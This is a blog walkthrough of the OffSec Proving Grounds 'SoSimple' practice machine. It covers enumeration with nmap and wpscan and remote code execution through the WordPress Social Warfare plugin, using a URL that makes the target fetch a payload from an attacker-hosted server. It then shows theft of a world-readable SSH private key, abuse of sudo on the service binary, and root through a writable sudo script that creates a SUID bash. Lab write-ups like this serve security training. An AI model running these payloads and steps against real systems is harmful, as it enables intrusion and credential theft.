---
title: "OffSec PG - SoSimple Writeup | Prom3thean"
description: "OffSec Proving Grounds SoSimple machine walkthrough covering WordPress enumeration, Social Warfare plugin exploitation (CVE-2021-4434), remote code execution, SSH key abuse, sudo misconfigurations, and privilege escalation from www-data to root."
head:
  - - meta
    - property: og:type
      content: article
  - - meta
    - property: og:site_name
      content: Prom3thean
  - - meta
    - property: og:title
      content: "OffSec PG - SoSimple Writeup | Prom3thean"
  - - meta
    - property: og:description
      content: "OffSec Proving Grounds SoSimple machine walkthrough covering WordPress enumeration, Social Warfare plugin exploitation (CVE-2021-4434), remote code execution, SSH key abuse, sudo misconfigurations, and privilege escalation from www-data to root."
---


# OffSec PG - SoSimple 

## Recon

### nmap

`nmap` found two open ports,  `SSH (22)`, `HTTP (80)`:
```bash
nmap -p- -sCV 192.168.105.78
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-27 08:59 EST
Nmap scan report for 192.168.105.78
Host is up (0.21s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 b4:d0:70:64:36:e0:cd:12:0d:1c:eb:69:5b:3b:c5:58 (RSA)
|   256 c0:13:04:d9:87:ce:e5:2d:80:52:4f:32:1b:8b:48:0c (ECDSA)
|_  256 dd:a0:ef:ec:2d:08:6e:f0:e1:b4:02:f8:1d:a9:ef:51 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: So Simple
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.53 seconds
```

### HTTP (Port 80)

![](assets/SoSimple/file-20261227085858773.png)

![](assets/SoSimple/file-20261227085959553.png)

There was just a simple HTML page with nothing in the source code , so i decided to  run `gobuster` to find hidden directories.


![](assets/SoSimple/file-20261227090326561.png)

If founds `/wordpress` directory.
#### /wordpress

![](assets/SoSimple/file-20261227090307210.png)


#### Tech stack

I used the `Wappalyzer` browser extension to identify the technologies this site uses and found that it is running `Social Warfare` WordPress plugin.

![](assets/SoSimple/file-20261227091211899.png)

#### wpscan 

We can utilize `wpscan` to fingerprint WordPress sites, identify the WordPress version, theme,  and plugin in use along with any known vulnerabilities, and enumerate  users.You will need to register for a free account on [wpscan](https://wpscan.com) to get an API token, and then export it as then `WPSCAN_API_TOKEN` environment variable.

```bash
export WPSCAN_API_TOKEN=<YOUR_API_TOKEN>
```

```bash
wpscan -e --url http://192.168.105.78/wordpress/                   
```

![](assets/SoSimple/file-20261227100747170.png)

`Wpscan` found an unauthenticated `RCE` vulnerability in `social-warfare` plugin, and a quick Google search confirmed that it is vulnerable to `CVE-2021-4434`.

## Foothold as www-data

I have read [this](https://unit42.paloaltonetworks.com/exploits-in-the-wild-for-wordpress-social-warfare-plugin-cve-2019-9978/) article to found technical details and `POC`.Here is how the exploit works:

First, we host a payload like `<pre>system('cat /etc/passwd')</pre>` using Python's simple HTTP server.

```bash
cat payload.txt     
<pre>system('cat /etc/passwd')</pre>
```

```bash
python -m http.server
```

Then we can visit following URL achieve `RCE`:

```
http://192.168.105.78/wordpress/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://<Attacker_IP>:8000/payload.txt
```

![](assets/SoSimple/file-20261227095850010.png)

Then I hosted following payload and popped a shell as `www-data`:

![](assets/SoSimple/file-20261227100113523.png)


We can grab user flag from max user home directory.

```bash
www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max$ ls  
local.txt  personal.txt  this  user.txt  

www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max$ cat local.txt    
<REDACTED>  
```

## Shell as max

Max's SSH private key had weak permission making it world readable. I copied it to my attacker machine and SSH as max.
```bash
www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max/.ssh$ ls -la
total 20
drwxr-xr-x 2 max  max  4096 Jul 14  2020 .
drwxr-xr-x 7 max  max  4096 Aug 22  2020 ..
-rw-r--r-- 1 max  max   568 Jul 14  2020 authorized_keys
-rwxr-xr-x 1 root root 2602 Jul 14  2020 id_rsa
-rw-r--r-- 1 root root  568 Jul 14  2020 id_rsa.pub
www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max/.ssh$ cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
<SNIP>
```

```bash
chmod 600 id_rsa 
 
ssh -i id_rsa max@192.168.105.78

max@lab-pg-20-ubuntu20-sosimple1-242-055:~$ id
uid=1000(max) gid=1000(max) groups=1000(max),4(adm),24(cdrom),30(dip),46(plugdev),116(lxd)
```

In the meantime, you can fall into some rabbit holes as well:


```bash
www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max$ cat this/is/maybe/the/way/to/a/rabbit_hole/rabbit-hole.txt 
             _\_.                  ._/_
          .\'    ```-`\|    |/'-'''    `/.
        .\'            \|  |/            `/.
     \.\'               \||/               `/./
    .'              ._._ || _._.              `.
   ./             ./'  | || |  `\.             \.
  /'            .'\ \  / /\ \  / /`.            `\
 /|            /|  \ \/ /..\ \/ /  |\            |\
 /|            /  /'   .\||/.   `\  \            |\
  /|          /` .'.---.    .---.`. '\          |\
   '/-/|--|-/'  / /     \  /     \ \  `\-|--|\-\`
               | /       \/       \ |
               | `.   ._()()_.   .' |
            _\_\|  `._\.    ./_.'  |/_/_
        \_\`            \__/            '/_/
      \`    ____     o   /\   o     ____    '/
      =   .'`.   o    o /  \ o   o    .'`.   =
      '/  |   `._____..'    `.._____.'   |  \`
      -/        \                  /        \-
       '/-       \       ..       /       -\`
         '/     _.\      `'      /._     \` 
          '//-''   \     ||     /   ``-\\`
                    \____/\____/


```


```bash
www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max$ cat this/is/maybe/the/way/to/a/password/password.txt 
Haha, you wish!! :)

www-data@lab-pg-20-ubuntu20-sosimple1-242-055:/home/max$ cat this/is/maybe/the/way/to/a/private_key/id_rsa 
-----BEGIN RSA Rubbish Key-----
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm
-----END RSA Rubbish Key----- 
```



## Shell as steven

User max can run `/usr/sbin/service` binary as user steven without a password. 

```bash
max@lab-pg-20-ubuntu20-sosimple1-242-055:~$ sudo -l
Matching Defaults entries for max on lab-pg-20-ubuntu20-sosimple1-242-055:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User max may run the following commands on lab-pg-20-ubuntu20-sosimple1-242-055:
    (steven) NOPASSWD: /usr/sbin/service

```

We can utilize [GTFOBins](https://gtfobins.org/) project find ways to bypass local security restriction using Unix binaries for privilege escalation. 
![](assets/SoSimple/file-20261227102107172.png)

Here is how to abuse `/usr/sbin/service` binary to get a shell as steven :  


![](assets/SoSimple/file-20261228105415465.png)

## Shell as root

```bash
steven@lab-pg-20-ubuntu20-sosimple1-240-182:/$ sudo -l
Matching Defaults entries for steven on lab-pg-20-ubuntu20-sosimple1-240-182:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User steven may run the following commands on lab-pg-20-ubuntu20-sosimple1-240-182:
    (root) NOPASSWD: /opt/tools/server-health.sh
```

Steven can run `/opt/tools/server-health.sh` script as root without a password, but there is no such script.However, steven has write access to `/opt` directory. We can put anything that we want into that script and run it as root. So i added the `SUID` bit to a copy of bash binary and got a root shell .

Steven has write access to `/opt` :

```bash
steven@lab-pg-20-ubuntu20-sosimple1-240-182:/$ ls -ld /opt/
drwxr-xr-x 2 steven steven 4096 Sep  3  2020 /opt/
```

So create the missing script ourselves and give it execute permission :

```bash
steven@lab-pg-20-ubuntu20-sosimple1-242-055:/$ mkdir -p /opt/tools
steven@lab-pg-20-ubuntu20-sosimple1-242-055:/$ echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /opt/tools/server-health.sh
steven@lab-pg-20-ubuntu20-sosimple1-242-055:/$ chmod +x /opt/tools/server-health.sh 
```

Execute the script with sudo :

```bash
steven@lab-pg-20-ubuntu20-sosimple1-240-182:/$ sudo /opt/tools/server-health.sh 
```

Now `/tmp/bash` binary has  the`SUID` bit set. We can execute it with `-p` flag to obtain a root shell :

```bash
steven@lab-pg-20-ubuntu20-sosimple1-242-055:/$ /tmp/bash -p
bash-5.0# id
uid=1001(steven) gid=1001(steven) euid=0(root) egid=0(root) groups=0(root),1001(steven)

bash-5.0# cd /root
bash-5.0# ls
flag.txt  proof.txt  set-net.sh  snap
bash-5.0# cat proof.txt 
<REDACTED>
```